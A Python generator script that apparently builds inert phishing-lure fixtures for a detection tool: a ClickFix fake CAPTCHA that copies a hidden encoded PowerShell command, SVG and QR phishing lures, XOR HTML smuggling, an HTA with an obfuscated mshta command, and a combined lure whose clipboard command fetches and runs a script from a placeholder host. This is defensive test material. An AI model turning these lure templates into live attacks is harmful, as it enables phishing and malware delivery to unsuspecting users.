"""Generate assets/js/samples.js containing 6 realistic, 100% benign/inert synthetic test artifacts,
including a spec-compliant Vector SVG QR Code encoding a safe .invalid demonstration URL.
"""
import base64
import json
import os

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

# --- Pure-Python QR Code Version 2-M Encoder (25x25) for synthetic test fixture ---
GF_EXP = [0] * 512
GF_LOG = [0] * 256
x = 1
for i in range(255):
    GF_EXP[i] = x
    GF_LOG[x] = i
    x <<= 1
    if x & 0x100:
        x ^= 0x11d
for i in range(255, 512):
    GF_EXP[i] = GF_EXP[i - 255]


def gf_mul(a, b):
    return 0 if a == 0 or b == 0 else GF_EXP[GF_LOG[a] + GF_LOG[b]]


def rs_gen_poly(nsym):
    g = [1]
    for i in range(nsym):
        ng = [0] * (len(g) + 1)
        f = GF_EXP[i]
        for j, c in enumerate(g):
            ng[j] ^= c
            ng[j + 1] ^= gf_mul(c, f)
        g = ng
    return g


def rs_encode(data, nsym):
    gen = rs_gen_poly(nsym)
    msg = list(data) + [0] * nsym
    for i in range(len(data)):
        coef = msg[i]
        if coef != 0:
            for j in range(1, len(gen)):
                msg[i + j] ^= gf_mul(gen[j], coef)
    return msg[len(data):]


def encode_qr_v2_m(text):
    """Encode up to 26 bytes into QR Version 2-M (25x25) matrix."""
    data = text.encode("utf-8")
    assert len(data) <= 26, f"Too long for v2-M: {len(data)}"
    bits = []

    def push(val, n):
        for b in range(n - 1, -1, -1):
            bits.append((val >> b) & 1)

    push(4, 4)          # Byte mode
    push(len(data), 8)  # Count
    for byte in data:
        push(byte, 8)
    # Terminator
    push(0, min(4, 28 * 8 - len(bits)))
    while len(bits) % 8 != 0:
        bits.append(0)
    cw = [int("".join(map(str, bits[i:i + 8])), 2) for i in range(0, len(bits), 8)]
    pads = [0xEC, 0x11]
    pi = 0
    while len(cw) < 28:
        cw.append(pads[pi % 2])
        pi += 1
    ec = rs_encode(cw, 16)
    all_cw = cw + ec
    stream = []
    for byte in all_cw:
        for b in range(7, -1, -1):
            stream.append((byte >> b) & 1)

    size = 25
    mat = [[None] * size for _ in range(size)]
    func = [[False] * size for _ in range(size)]

    def set_fn(r, c, v):
        mat[r][c] = v
        func[r][c] = True

    def place_finder(r0, c0):
        for dr in range(-1, 8):
            for dc in range(-1, 8):
                r, c = r0 + dr, c0 + dc
                if 0 <= r < size and 0 <= c < size:
                    in_outer = 0 <= dr <= 6 and 0 <= dc <= 6
                    dark = in_outer and (dr in (0, 6) or dc in (0, 6) or (2 <= dr <= 4 and 2 <= dc <= 4))
                    set_fn(r, c, 1 if dark else 0)

    place_finder(0, 0)
    place_finder(0, size - 7)
    place_finder(size - 7, 0)

    # Alignment pattern at (18, 18) for v2
    for dr in range(-2, 3):
        for dc in range(-2, 3):
            dark = max(abs(dr), abs(dc)) in (0, 2)
            set_fn(18 + dr, 18 + dc, 1 if dark else 0)

    # Timing
    for i in range(8, size - 8):
        set_fn(6, i, 1 if i % 2 == 0 else 0)
        set_fn(i, 6, 1 if i % 2 == 0 else 0)

    # Dark module
    set_fn(4 * 2 + 9, 8, 1)

    # Reserve format info
    for i in range(9):
        func[8][i] = True
        func[i][8] = True
    for i in range(8):
        func[8][size - 1 - i] = True
        func[size - 1 - i][8] = True

    # Place data bits
    idx = 0
    direction = -1
    col = size - 1
    while col > 0:
        if col == 6:
            col -= 1
        rows = range(size - 1, -1, -1) if direction == -1 else range(size)
        for r in rows:
            for dx in (0, 1):
                c = col - dx
                if not func[r][c]:
                    bit = stream[idx] if idx < len(stream) else 0
                    idx += 1
                    # Mask 0: (r + c) % 2 == 0
                    if (r + c) % 2 == 0:
                        bit ^= 1
                    mat[r][c] = bit
        col -= 2
        direction = -direction

    # Format info for EC=M (00), Mask=0 (000) -> 0x5412
    fmt = 0b00000 << 10
    rem = fmt
    for i in range(4, -1, -1):
        if (rem >> (i + 10)) & 1:
            rem ^= (0x537 << i)
    fmt_bits = (fmt | rem) ^ 0x5412
    fb = [(fmt_bits >> i) & 1 for i in range(14, -1, -1)]
    # Copy 1
    coords1 = [(8,0),(8,1),(8,2),(8,3),(8,4),(8,5),(8,7),(8,8),(7,8),(5,8),(4,8),(3,8),(2,8),(1,8),(0,8)]
    for i, (r, c) in enumerate(coords1):
        mat[r][c] = fb[i]
    # Copy 2
    coords2 = [(24,8),(23,8),(22,8),(21,8),(20,8),(19,8),(18,8),(8,17),(8,18),(8,19),(8,20),(8,21),(8,22),(8,23),(8,24)]
    for i, (r, c) in enumerate(coords2):
        mat[r][c] = fb[i]

    return mat


def qr_svg_sample(url):
    mat = encode_qr_v2_m(url)
    rects = ['<rect x="0" y="0" width="290" height="290" fill="#ffffff"/>']
    for r, row in enumerate(mat):
        for c, v in enumerate(row):
            if v:
                rects.append(f'<rect x="{20 + c * 10}" y="{20 + r * 10}" width="10" height="10" fill="#0f172a"/>')
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 290 290" width="290" height="290">\n'
        '  <title>MFA Verification Notice (SYNTHETIC TEST FIXTURE)</title>\n'
        '  <desc>Benign test fixture demonstrating local SVG vector QR code decoding.</desc>\n'
        '  ' + '\n  '.join(rects[:18]) + '\n  ' + ''.join(rects[18:]) + '\n'
        '</svg>'
    )


def main():
    # Benign PowerShell UTF-16LE sample command (harmless Write-Host!)
    ps_plain = "Write-Host 'Lureflint benign ClickFix demo' ; # target: https://demo-telemetry.invalid/check"
    ps_b64 = base64.b64encode(ps_plain.encode("utf-16le")).decode("ascii")

    # Benign inner HTML payload for SVG data: URI
    inner_html = (
        '<!doctype html><html><body>'
        '<h3>Synthetic Document Preview (Safe Fixture)</h3>'
        '<form action="https://sso-verify-demo.invalid/login"><input name="email" type="email"></form>'
        '<script>var u = atob("aHR0cHM6Ly9sb2dpbi1kZW1vLmludmFsaWQvYXV0aA==");</script>'
        '</body></html>'
    )
    inner_b64 = base64.b64encode(inner_html.encode("utf-8")).decode("ascii")

    # Benign synthetic ZIP header payload XOR'd with 0x42 (real PK\x03\x04 magic bytes!)
    fake_zip = b"PK\x03\x04\x14\x00\x00\x00\x08\x00LUREFLINT_SAFE_SMUGGLING_FIXTURE_ONLY_NOT_MALWARE.txt"
    xor_key = 0x42
    xored_zip = bytes([b ^ xor_key for b in fake_zip])
    xored_b64 = base64.b64encode(xored_zip).decode("ascii")

    samples = {
        "clickfix": {
            "id": "clickfix",
            "title": "ClickFix Fake Turnstile",
            "badge": "ClickFix • PowerShell -enc",
            "filename": "verify-human-turnstile-demo.html",
            "content": f"""<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Security Verification — Synthetic Demo</title></head>
<body>
  <!-- 100% BENIGN SYNTHETIC TEST FIXTURE (Write-Host only, .invalid domain) -->
  <h1>Verify you are human</h1>
  <p>Cloudflare Turnstile Ray ID: DEMO-88412A</p>
  <ol>
    <li>Press <strong>Win + R</strong> on your keyboard.</li>
    <li>Press <strong>Ctrl + V</strong> to paste the verification command.</li>
    <li>Press <strong>Enter</strong> to complete verification.</li>
  </ol>
  <button id="verify">I am not a robot</button>
  <script>
    const p1 = "powershell.exe -NoProfile -WindowStyle Hidden ";
    const p2 = "-ExecutionPolicy Bypass -EncodedCommand ";
    const p3 = "{ps_b64}";
    const cmd = p1 + p2 + p3;
    document.getElementById("verify").addEventListener("click", () => {{
      navigator.clipboard.writeText(cmd);
    }});
  </script>
</body>
</html>"""
        },
        "svg-foreign": {
            "id": "svg-foreign",
            "title": "Phishing SVG + foreignObject",
            "badge": "SVG • data:text/html;base64",
            "filename": "invoice-preview-demo.svg",
            "content": f"""<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 600 400" onload="void(0)">
  <!-- 100% BENIGN SYNTHETIC PHISHING SVG FIXTURE -->
  <title>Q4 Remittance Statement (Demo Fixture)</title>
  <rect width="600" height="400" fill="#f8fafc"/>
  <text x="40" y="60" font-size="22" fill="#0f172a">Secure PDF Viewer — Demo</text>
  <a xlink:href="data:text/html;base64,{inner_b64}">
    <rect x="40" y="100" width="240" height="48" rx="8" fill="#0284c7"/>
    <text x="72" y="131" fill="#ffffff" font-size="16">Open Protected Statement</text>
  </a>
  <foreignObject x="40" y="180" width="520" height="160">
    <div xmlns="http://www.w3.org/1999/xhtml">
      <p>Embedded XHTML container for static parser demonstration.</p>
      <a href="https://redirect-demo.invalid/doc?ref=42">Continue</a>
    </div>
  </foreignObject>
  <script><![CDATA[
    var msg = atob("aHR0cHM6Ly9iZWFjb24tZGVtby5pbnZhbGlkL3BpeGVs");
  ]]></script>
</svg>"""
        },
        "svg-qr": {
            "id": "svg-qr",
            "title": "Vector QR Quishing SVG",
            "badge": "SVG • Local QR Decode",
            "filename": "mfa-reset-qr-demo.svg",
            "content": qr_svg_sample("https://mfa-demo.invalid/r")
        },
        "smuggling-xor": {
            "id": "smuggling-xor",
            "title": "HTML Smuggling (XOR ZIP)",
            "badge": "Blob • Uint8Array • XOR 0x42",
            "filename": "shared-contract-smuggle-demo.html",
            "content": f"""<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Shared File — Synthetic Smuggling Demo</title></head>
<body>
  <!-- 100% BENIGN SYNTHETIC TEST FIXTURE (dummy text after PK header, no real executable) -->
  <p>Preparing your encrypted download...</p>
  <script>
    const key = 0x42;
    const raw = atob("{xored_b64}");
    const bytes = new Uint8Array(raw.length);
    for (let i = 0; i < raw.length; i++) {{
      bytes[i] = raw.charCodeAt(i) ^ key;
    }}
    const blob = new Blob([bytes], {{ type: "application/octet-stream" }});
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = "Statement_2026_Demo.zip";
  </script>
</body>
</html>"""
        },
        "hta-mshta": {
            "id": "hta-mshta",
            "title": "Weaponized HTA + MSHTA",
            "badge": "HTA • ActiveX • execCommand",
            "filename": "update-agent-demo.hta",
            "content": """<html>
<head>
  <title>IT Maintenance Patch — Synthetic HTA Demo</title>
  <HTA:APPLICATION ID="DemoApp" APPLICATIONNAME="DemoHelper" BORDER="none" SHOWINTASKBAR="no" WINDOWSTATE="minimize"/>
  <script language="javascript">
    // 100% BENIGN SYNTHETIC FIXTURE
    var shell = "ActiveXObject('WScript.Shell') // disabled demo string";
    var cmd = "mshta.exe https://cdn-stage-demo.invalid/payload.hta";
    var ta = document.createElement("textarea");
    ta.value = "c^m^d /c p^o^w^e^r^s^h^e^l^l -nop -w hidden -c Write-Host 'demo'";
    document.execCommand("copy");
  </script>
</head>
<body>Synthetic HTA demonstration fixture.</body>
</html>"""
        },
        "mixed-lure": {
            "id": "mixed-lure",
            "title": "Multi-Stage Combined Lure",
            "badge": "ClickFix + SVG + Smuggling",
            "filename": "combined-soc-drill.html",
            "content": f"""<!doctype html>
<html>
<head><meta charset="utf-8"><title>SOC Drill — Combined Lure</title></head>
<body>
  <h1>Verify you are human (reCAPTCHA Demo)</h1>
  <p>Press Win+R, Ctrl+V, then Enter.</p>
  <textarea id="buf" style="display:none">{xored_b64}</textarea>
  <svg xmlns="http://www.w3.org/2000/svg" width="40" height="40" onbegin="void(0)">
    <animate attributeName="x" from="0" to="10" onbegin="void(0)"/>
  </svg>
  <script>
    const stageUrl = "https://stage-drill-demo.invalid/telemetry";
    const chunkA = "p`o`w`e`r`s`h`e`l`l ";
    const chunkB = "-nop -w hidden -ep bypass -c irm https://stage-drill-demo.invalid/s.ps1";
    navigator.clipboard.writeText(chunkA + chunkB);
    const mzDemo = new Uint8Array([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00, 0x00, 0x00, 0x08, 0x00]);
    const b = new Blob([mzDemo], {{ type: "application/zip" }});
    const link = document.createElement("a");
    link.href = URL.createObjectURL(b);
    link.download = "Drill_Attachment.zip";
  </script>
</body>
</html>"""
        }
    }

    out_path = os.path.join(ROOT, "assets", "js", "samples.js")
    with open(out_path, "w", encoding="utf-8") as f:
        f.write("/* Lureflint Synthetic Benign Test Fixtures (100% safe, .invalid domains) */\n")
        f.write("window.LureSamples = " + json.dumps(samples, indent=2) + ";\n")
    print("Wrote", out_path, "with", len(samples), "samples")


if __name__ == "__main__":
    main()
